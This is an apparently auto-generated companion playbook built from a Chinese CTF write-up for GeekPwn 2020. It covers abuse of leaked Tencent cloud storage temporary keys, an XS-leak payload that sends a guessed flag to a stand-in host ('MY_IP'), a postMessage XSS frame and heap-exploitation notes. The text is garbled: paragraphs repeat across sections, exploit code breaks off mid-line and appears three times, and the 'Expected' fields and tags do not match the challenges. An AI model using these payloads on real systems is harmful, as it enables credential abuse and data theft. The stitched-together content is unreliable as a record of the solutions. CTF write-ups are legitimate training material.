# GeekPwn 云上挑战赛

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-6929FBAAC572AFDF`
> Repository: r3kapig/writeup
> Original path: 20200714-geekpwn/README.md
> Source: https://github.com/r3kapig/writeup/blob/619a9df412a98292627d4be46010065fe09f50b5/20200714-geekpwn/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `xss`
**Platform:** 20200714 Geekpwn
**Difficulty:** 

## Description

右键查看HTML源代码可以得到如下js，可以发现是一个腾讯云对象存储，给了存储桶名称和地区，然后采用的临时密钥，临时密钥可以在/GetTempKey?path=/upload这里可以得到 既然已经得到了存储桶的信息和临时密钥，就可以对Bucket进行操作了。官方Node.js SDK文档：https://cloud.tencent.com/document/product/436/8629 在这个文档里给出了查询对象列表和下载对象的相关代码，所以只需要用临时密钥做授权，先查询对象然后发现flag的位置，之后把flag下载下来就可以了。 不过官方文档里给的代码有一些需要改的，比如把tmpSecretId改成TmpSecretId(首字母大写)，简单修改一下改成和题目相符的，之后就可以直接用了。先prefix为'' 读出来f1L9@这个目录，然后读这个目录下文件发现flag.txt，之后把flag.txt下载下来就可以啦

## Concept

右键查看HTML源代码可以得到如下js，可以发现是一个腾讯云对象存储，给了存储桶名称和地区，然后采用的临时密钥，临时密钥可以在/GetTempKey?path=/upload这里可以得到 既然已经得到了存储桶的信息和临时密钥，就可以对Bucket进行操作了。官方Node.js SDK文档：https://cloud.tencent.com/document/product/436/8629 在这个文档里给出了查询对象列表和下载对象的相关代码，所以只需要用临时密钥做授权，先查询对象然后发现flag的位置，之后把flag下载下来就可以了。 不过官方文档里给的代码有一些需要改的，比如把tmpSecretId改成TmpSecretId(首字母大写)，简单修改一下改成和题目相符的，之后就可以直接用了。先prefix为'' 读出来f1L9@这个目录，然后读这个目录下文件发现flag.txt，之后把flag.txt下载下来就可以啦

## Objective

Reproduce the documented solution for GeekPwn 云上挑战赛 and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- cosplay
- cosplay (command 2)
- no-xss
- umsg

## Tools

python, pwntools, gdb, file, pycryptodome

## Phases

### analysis: cosplay

右键查看HTML源代码可以得到如下js，可以发现是一个腾讯云对象存储，给了存储桶名称和地区，然后采用的临时密钥，临时密钥可以在/GetTempKey?path=/upload这里可以得到 既然已经得到了存储桶的信息和临时密钥，就可以对Bucket进行操作了。官方Node.js SDK文档：https://cloud.tencent.com/document/product/436/8629 在这个文档里给出了查询对象列表和下载对象的相关代码，所以只需要用临时密钥做授权，先查询对象然后发现flag的位置，之后把flag下载下来就可以了。 不过官方文档里给的代码有一些需要改的，比如把tmpSecretId改成TmpSecretId(首字母大写)，简单修改一下改成和题目相符的，之后就可以直接用了。先prefix为'' 读出来f1L9@这个目录，然后读这个目录下文件发现flag.txt，之后把flag.txt下载下来就可以啦

```javascript
var Bucket = '933kpwn-1253882285';
var Region = 'ap-shanghai';

var cos = new COS({
    getAuthorization: function (options, callback) {
        var url = '/GetTempKey?path=/upload';
        var xhr = new XMLHttpRequest();
        xhr.open('GET', url, true);
        xhr.onload = function (e) {
            try {
                var data = JSON.parse(e.target.responseText);
                var credentials = data.Credentials;
            } catch (e) {
            }
            if (!data || !credentials) return console.error('credentials invalid');
            callback({
                TmpSecretId: credentials.TmpSecretId,
                TmpSecretKey: credentials.TmpSecretKey,
                XCosSecurityToken: credentials.Token,
                ExpiredTime: data.ExpiredTime,
            });
        };
        xhr.send();
    }
});
```

### analysis: cosplay (command 2)

右键查看HTML源代码可以得到如下js，可以发现是一个腾讯云对象存储，给了存储桶名称和地区，然后采用的临时密钥，临时密钥可以在/GetTempKey?path=/upload这里可以得到 既然已经得到了存储桶的信息和临时密钥，就可以对Bucket进行操作了。官方Node.js SDK文档：https://cloud.tencent.com/document/product/436/8629 在这个文档里给出了查询对象列表和下载对象的相关代码，所以只需要用临时密钥做授权，先查询对象然后发现flag的位置，之后把flag下载下来就可以了。 不过官方文档里给的代码有一些需要改的，比如把tmpSecretId改成TmpSecretId(首字母大写)，简单修改一下改成和题目相符的，之后就可以直接用了。先prefix为'' 读出来f1L9@这个目录，然后读这个目录下文件发现flag.txt，之后把flag.txt下载下来就可以啦

```javascript
var request = require('request');
var COS = require('cos-nodejs-sdk-v5');
var fs = require('fs');
var cos = new COS({
    getAuthorization: function (options, callback) {
        // 异步获取临时密钥
        request({
            url: 'http://{target_ip}:20763/GetTempKey?path=/upload',
            data: {
                // 可从 options 取需要的参数
            }
        }, function (err, response, body) {
            // console.log(response)
            try {
                var data = JSON.parse(body);
                // console.log(data)
                var credentials = data.Credentials;   //note:首字母大写
                // console.log(credentials)
            } catch(e) {console.log(e)}
            if (!data || !credentials) return console.error('credentials invalid!!');
            callback({
                TmpSecretId: credentials.TmpSecretId,        // 临时密钥的 tmpSecretId
                TmpSecretKey: credentials.TmpSecretKey,      // 临时密钥的 tmpSecretKey
                XCosSecurityToken: credentials.Token, // 临时密钥的 sessionToken
                ExpiredTime: data.ExpiredTime,               // 临时密钥失效时间戳，是申请临时密钥时，时间戳加 durationSeconds
            });
        });
    }
});

//note:先prefix为'' 读出来f1L9@这个目录，然后读这个目录下文件发现flag.txt
cos.getBucket({
    Bucket: '933kpwn-1253882285', /* 必须 */
    Region: 'ap-shanghai',     /* 必须 */
    Prefix: 'f1L9@/',           /* 非必须 */
}, function(err, data) {
    console.log(data)   //note:这里要改改 不要用data.content
});

//文件读取
cos.getObject({
    Bucket: '933kpwn-1253882285', /* 必须 */
    Region: 'ap-shanghai',    /* 必须 */
    Key: 'f1L9@/flag.txt',              /* 必须 */
    Output: fs.createWriteStream('./exampleobject.txt'),
}, function(err, data) {
    console.log(err || data);
});
```

### analysis: no-xss

根据 /search 接口的状态码 200 / 404 可以利用 的 onload / onerror 逐字节爆 flag。 exp:

**Expected:** function log(x) {
        var im=document.createElement('img');
        im.src='http://MY_IP/log?'+x;
        document.body.appendChild(im);
    }
    log('load');
    function g(s) {
        log('done='+s);
        tryy(s);
    }
    function tryy(pfx) {
        ['{','}','q','w','e','r','t','y','u','i','o','p','a','s','d','f','g','h','j','k','l','z','x','c','v','b','n','m','-','_','1','2','3','4','5','6','7','8','9','0'].forEach((c)=>{
            document.write('');
        });
    }
    tryy('');

### analysis: umsg

index.js里有监听器，典型的postmessage xss。 而且跟当年鹅厂的洞很像：https://zhuanlan.zhihu.com/p/25586887 测一下debug，能直接通信 bot没限制ur。vps引iframe来打就行了，用子域过match

Documented artifact:

    let frame = document.getElementById("frame"); // I don't like being implicit.
    frame.src = "http://umsg.iffi.top:3000/";
    //frame.src = "http://ctf.localhost.com/password.html";

    frame.onload =function(){
      document.getElementById("frame").contentWindow.postMessage({"action":"append","payload":""},"*")
    }

### analysis: BabyPwn

libc 2.23 两个漏洞： 1）show 时 index 采用了有符号数比较，可以传负值泄露 libc。 2）add 的 size 为 0 时，可以一直溢出 然后就没什么好说的了，直接 house of orange from pwn import * from ctypes import * import os from Crypto.Cipher import AES from binascii import b2a_hex, a2b_hex import struct import roputils as rop remote_addr = "{target_ip}" remote_port = 14546 uselibc = 2 #0 for no,1 for i386,2 for x64 local = 0 haslibc = 1 atta = 1 pc = './chall' pwn_elf = ELF(pc) def change_ld(binary, ld): """ Force to use assigned new ld.so by changing the

Documented artifact:
### PaperPrinter
给了 sleep 的 8~19 bit，然后通过 sleep 的后 12 bit 为 0x2XX，得到 libc 版本应该为 2.23（具体为 10 还是 11 无法得知，但可以通过之前题目的 libc 猜测为相同版本）。
程序 mmap 出来了一段空间，可以任意释放和修改 mmap 的内容。既然是 libc2.23 且我们只有两次 malloc 的机会（一次 malloc（0x138），一次 strdup），所以首先考虑布局 chunk 造成 unsortedbin attack。
题目的麻烦点在于没有地址泄露（需要 heap 和 libc 地址），所以要利用不断释放和申请 chunk 在合适的位置预留堆地址（FILE_IO vtable 用）和 libc 地址，然后又已知 sleep 的中间 12 位，可以部分覆写 libc 地址（爆破 4 bit）到 system，然后就又是熟悉的配方（house of orange）

**Expected:** ### EasyShell
没啥好说的，格式化字符串。唯一的难点在于劫持控制流后怎么迁移栈。

### analysis: BabyPwn (command 2)

libc 2.23 两个漏洞： 1）show 时 index 采用了有符号数比较，可以传负值泄露 libc。 2）add 的 size 为 0 时，可以一直溢出 然后就没什么好说的了，直接 house of orange from pwn import * from ctypes import * import os from Crypto.Cipher import AES from binascii import b2a_hex, a2b_hex import struct import roputils as rop remote_addr = "{target_ip}" remote_port = 14546 uselibc = 2 #0 for no,1 for i386,2 for x64 local = 0 haslibc = 1 atta = 1 pc = './chall' pwn_elf = ELF(pc) def change_ld(binary, ld): """ Force to use assigned new ld.so by changing the

Documented artifact:
### PlayTheNew
libc2.30 且使用了 seccomp（只能 open，read，write，mprotect...）
使用了 calloc，所以 tcache 就不用想了，方法就是 smallbin attack（感觉考烂了）修改 mmap 的第一个 qword，然后就可以劫持控制流了，然后就又是怎么迁移栈的问题了。
我们可以从 libc 中找到如下一个片段：

我们 rdi 可控（且 rdi 指向内容也可控），所以 rbp 就可以控制了，所以我们只要布局好，让程序走到 call rax（rax 也可控），就既能修改了 rbp，然后又能把程序控制流再劫持回来。然后就没有然后了（mprotect + orw）

**Expected:** ### EasyShell
没啥好说的，格式化字符串。唯一的难点在于劫持控制流后怎么迁移栈。

### analysis: BabyPwn (command 3)

libc 2.23 两个漏洞： 1）show 时 index 采用了有符号数比较，可以传负值泄露 libc。 2）add 的 size 为 0 时，可以一直溢出 然后就没什么好说的了，直接 house of orange from pwn import * from ctypes import * import os from Crypto.Cipher import AES from binascii import b2a_hex, a2b_hex import struct import roputils as rop remote_addr = "{target_ip}" remote_port = 14546 uselibc = 2 #0 for no,1 for i386,2 for x64 local = 0 haslibc = 1 atta = 1 pc = './chall' pwn_elf = ELF(pc) def change_ld(binary, ld): """ Force to use assigned new ld.so by changing the

Documented artifact:
### ChildShell
格式化字符串 + chroot 逃逸
子进程用了 bss 段作为栈空间，所以直接格式化字符串修改返回地址劫持控制流
沙箱逃逸直接使用 ptrace 去修改父进程的代码段就可以了（修改 wait 后的代码）
swings tql！

**Expected:** ### EasyShell
没啥好说的，格式化字符串。唯一的难点在于劫持控制流后怎么迁移栈。

## Source

- Repository: `r3kapig/writeup`
- Path: `20200714-geekpwn/README.md`
- Commit: `619a9df412a98292627d4be46010065fe09f50b5`
- URL: https://github.com/r3kapig/writeup/blob/619a9df412a98292627d4be46010065fe09f50b5/20200714-geekpwn/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
